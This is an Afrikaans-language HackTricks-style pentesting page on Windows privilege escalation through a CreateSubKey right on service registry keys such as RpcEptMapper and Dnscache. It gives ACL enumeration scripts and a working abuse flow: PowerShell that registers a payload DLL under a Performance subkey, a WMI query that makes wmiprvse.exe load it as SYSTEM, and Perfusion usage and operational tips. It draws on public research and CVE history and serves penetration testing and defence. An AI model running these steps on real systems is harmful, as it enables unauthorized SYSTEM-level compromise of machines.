# <span class="translation-source-anchor" id="appenddataaddsubdirectory-permission-over-service-registry"></span>AppendData/AddSubdirectory-toestemming oor diensregister

{{#include ../../banners/hacktricks-training.md}}

**Die oorspronklike plasing is** [**https://itm4n.github.io/windows-registry-rpceptmapper-eop/**](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="summary"></span>Opsomming

As jy net **`Create Subkey`** / **`AppendData/AddSubdirectory`** op ’n diensregistersleutel het, is dit steeds ’n goeie leidraad vir voorregteverhoging. Jy kan gewoonlik **nie** `ImagePath`, `ServiceDll` of ander bestaande waardes direk oorskryf nie, maar jy kan dalk steeds ’n **`Performance`** -kindersleutel skep onder:

- **`HKLM\SYSTEM\CurrentControlSet\Services\RpcEptMapper`**
- **`HKLM\SYSTEM\CurrentControlSet\Services\Dnscache`**
- Enige ander **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** -sleutel waar jou token **`KEY_CREATE_SUB_KEY`** het

Die truuk is dat Windows steeds die verouderde **PerfLib V1** -registrasiemodel ondersteun. As ’n diens ’n **`Performance`** -subsleutel het, kan Windows ’n DLL daarvandaan laai wanneer ’n verbruikertoepassing vir werkverrigtingstellers data aanvra.

Volgens Microsoft se dokumentasie is die minimum registrasie:<sup>[[1]](#references)</sup>

```text
HKLM\SYSTEM\CurrentControlSet\Services\<service>\Performance
  Library = C:\Path\payload.dll
  Open    = OpenPerfData
  Collect = CollectPerfData
  Close   = ClosePerfData
```

Die slotsom vir aanvallers is dus: **moenie ’n bevinding in ’n diensregister afskryf net omdat jy slegs `CreateSubKey` gekry het, eerder as `SetValue` nie**.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="why-this-is-enough-for-code-execution"></span>Waarom dit genoeg is vir kode-uitvoering

Die `Performance`-subsleutel bestaan **gewoonlik nie** by verstek op hierdie dienste nie, dus is **`KEY_CREATE_SUB_KEY`** die reg wat jy nodig het. Sodra die sleutel bestaan en `Library`/`Open`/`Collect`/`Close` bevat, kan enige **verbruiker van werkverrigtingstellers** die DLL-laaiwerk aktiveer.<sup>[[3]](#references)</sup>

’n Paar belangrike besonderhede:

- Die **`Library`** -waarde kan na ’n **volledige DLL-pad** verwys.
- Die DLL moet **`OpenPerfData`**, **`CollectPerfData`** en **`ClosePerfData`** uitvoer en `ERROR_SUCCESS` teruggee.
- Die kode loop in die **verbruiker se konteks**, **nie noodwendig in die kwesbare diensproses self nie**.
- In die klassieke `RpcEptMapper` / `Dnscache`-geval kan ’n **WMI-navraag oor werkverrigting** veroorsaak dat **`wmiprvse.exe`** die DLL as **`NT AUTHORITY\SYSTEM`** laai.

Daarom is hierdie reg maklik om tydens triage mis te kyk: die ouerdienssleutel is nie "volledig skryfbaar" nie, maar dit kan steeds as wapen gebruik word.

## <span class="translation-source-anchor" id="quick-enumeration"></span>Vinnige opsomming

Handmatige kontrole met **AccessChk**:

```bash
accesschk.exe -k -w hklm\system\currentcontrolset\services\rpceptmapper
accesschk.exe -k -w hklm\system\currentcontrolset\services\dnscache
```

PowerShell-voorbeeld om na laevoorreggebruikers met **`CreateSubKey`** op dienssleutels te soek:

```powershell
Get-ChildItem HKLM:\SYSTEM\CurrentControlSet\Services | ForEach-Object {
  $weak = (Get-Acl $_.PSPath).Access | Where-Object {
    $_.AccessControlType -eq 'Allow' -and
    ($_.RegistryRights -band [System.Security.AccessControl.RegistryRights]::CreateSubKey) -eq [System.Security.AccessControl.RegistryRights]::CreateSubKey -and
    $_.IdentityReference -match 'Users|Authenticated Users|INTERACTIVE|Network Configuration Operators'
  }
  if ($weak) {
    [pscustomobject]@{Service=$_.PSChildName; Principals=($weak.IdentityReference -join ', '); Rights=($weak.RegistryRights -join '; ')}
  }
}
```

Nuttige gereedskap:

- **PrivescCheck**: `Get-ModifiableRegistryPath` is spesifiek geskep om hierdie soort probleem op te spoor.<sup>[[3]](#references)</sup>
- **SharpUp**: `SharpUp.exe audit ModifiableServiceRegistryKeys`
- **Perfusion**: outomatiseer DLL-aflaai, `Performance`-registrasie, WMI-sneller, tokenduplisering en skoonmaak op ouer kwesbare teikens (byvoorbeeld: `Perfusion.exe -c cmd -i -k Dnscache`).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="abuse-flow"></span>Misbruikvloei

Skep die `Performance`-subsleutel en vul die vereiste waardes in:<sup>[[3]](#references)</sup>

```powershell
$svc = 'RpcEptMapper' # or Dnscache / NetBT / another vulnerable service
$k = "HKLM:\SYSTEM\CurrentControlSet\Services\$svc\Performance"
New-Item $k -Force | Out-Null
New-ItemProperty $k -Name Library -Value "$pwd\payload.dll" -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Open -Value 'OpenPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Collect -Value 'CollectPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Close -Value 'ClosePerfData' -PropertyType String -Force | Out-Null
```

Sneller dan ’n **bevoorregte** prestasieverbruiker. ’n Klassieke voorbeeld is ’n WMI-navraag oor `Win32_Perf*`-klasse:<sup>[[3]](#references)</sup>

```powershell
powershell.exe -NoProfile -Command "Get-WmiObject -List | Where-Object { $_.Name -like 'Win32_Perf*' } | Out-Null"
```

Operasionele notas:

- Om **`perfmon.exe`** te begin, is nuttig om te verifieer dat die tellerregistrasie korrek is, maar dit laai die DLL gewoonlik net in **jou eie gebruikerskonteks**.
- Vir ’n werklike LPE, sneller ’n **bevoorregte** verbruiker soos **WMI**.
- As jy jou eie uitbuiting skryf, laat die begin van `cmd.exe` direk vanuit die DLL jou gewoonlik met ’n dop in **sessie 0**. `Perfusion` los dit op deur die bevoorregte token te dupliseer na ’n proses wat opgeskort in die aanvaller se sessie geskep is.<sup>[[4]](#references)</sup>
- Pas die DLL-argitektuur by die teikenverbruiker aan (**x64 op x64-stelsels**).

## <span class="translation-source-anchor" id="version-notes--recent-developments"></span>Weergawe-aantekeninge / onlangse ontwikkelings

Histories was die ingeboude swak sleutels:<sup>[[4]](#references)</sup>

- **Windows 7 / Windows Server 2008 R2**: `RpcEptMapper` en `Dnscache`
- **Windows 8 / Windows Server 2012**: `RpcEptMapper`

`Perfusion` meld dat die opdaterings van **April 2021** die maklike uitbuitingsroete op opgedateerde **Windows 8 / Windows Server 2012** verwyder het, terwyl **Windows 7 / Windows Server 2008 R2** steeds deur **`Dnscache`** uitbuitbaar gebly het.<sup>[[4]](#references)</sup>

Hierdie primitief is **nie net geskiedenis nie**. In **Januarie 2025** het Microsoft ’n verwante AD DS-kwessie reggestel waar lede van **`Network Configuration Operators`** subsleutels onder **`Dnscache`** en **`NetBT`** kon skep, en dieselfde idee van **DLL-registrasie vir prestasietellers** hergebruik kon word om **SYSTEM** op ondersteunde stelsels te bereik.<sup>[[2]](#references)</sup>

Die moderne les is dus algemeen: wanneer ’n lae-bevoorregte prinsipaal **`CreateSubKey`** -toestemming op **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** het, kyk of ’n **`Performance`** -kindersleutel voldoende is voordat jy die bevinding van die hand wys.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Microsoft Learn - Skep die toepassing se Performance-sleutel](https://learn.microsoft.com/en-us/windows/win32/perfctrs/creating-the-applications-performance-key)
- [2] [BirkeP - Kwesbaarheid vir voorregte-eskalasie in Active Directory Domain Services (CVE-2025-21293)](https://birkep.github.io/posts/Windows-LPE/)
- [3] [itm4n - Onveilige registertoestemmings in die Windows RpcEptMapper-diens: EoP](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)
- [4] [itm4n - Perfusion (uitbuiting vir die kwesbaarheid in registersleuteltoestemmings van RpcEptMapper)](https://github.com/itm4n/Perfusion)

{{#include ../../banners/hacktricks-training.md}}
